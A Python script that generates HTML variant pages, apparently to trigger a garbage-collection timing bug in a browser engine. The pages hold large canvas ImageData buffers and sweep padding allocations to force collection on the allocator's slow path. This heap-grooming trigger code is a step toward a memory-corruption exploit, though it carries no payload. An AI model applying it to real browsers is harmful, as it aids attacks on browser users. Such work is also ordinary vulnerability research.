#!/usr/bin/env python3
"""Sixth round: force the view's cell allocation onto the slow path.

GC only enters the ConstructionContext window when the bump allocator runs dry, i.e.
allocateSlowCase. Sweeping a padding count of small cells moves the next allocation
across block boundaries, so some padding value must land the big wrap right at a
boundary. Heap is held over budget so that slow-path call actually collects.
"""
import os, sys

HEAD = """<!doctype html><meta charset=utf-8><title>pad</title>
<canvas id=c width=96 height=96></canvas>
<script>
var ctx = document.getElementById('c').getContext('2d');
var HOLD = %(hold)d, MB = %(mb)d, MAXPAD = %(maxpad)d, STEP = %(step)d, REP = %(rep)d;

var keep = [];
for (var k = 0; k < HOLD; k++) keep.push(ctx.createImageData(MB, 1));

var pad = [];
var acc = 0;
for (var p = 0; p < MAXPAD; p += STEP) {
  var a = [];
  for (var j = 0; j < p; j++) a[j] = {j: j, s: 'p' + j};
  pad.push(a.length);
  for (var r = 0; r < REP; r++) {
    var im = ctx.createImageData(MB, 1);
    acc += im.data.length;
    im = null;
  }
  if (pad.length > 256) pad.length = 0;
}
document.title = 'acc=' + acc;
</script>
"""

VARIANTS = {
    "pad1":  dict(hold=20, mb=4000000, maxpad=2048, step=1,  rep=1),
    "pad8":  dict(hold=20, mb=4000000, maxpad=2048, step=8,  rep=2),
    "pad32": dict(hold=20, mb=4000000, maxpad=4096, step=32, rep=4),
    "pad0":  dict(hold=20, mb=4000000, maxpad=1,    step=1,  rep=512),
}

def main():
    out = sys.argv[1]
    only = sys.argv[2:] or list(VARIANTS)
    os.makedirs(out, exist_ok=True)
    for name in only:
        with open(os.path.join(out, "v_%s.html" % name), "w") as fh:
            fh.write(HEAD % VARIANTS[name])
    print("wrote %d" % len(only))

main()
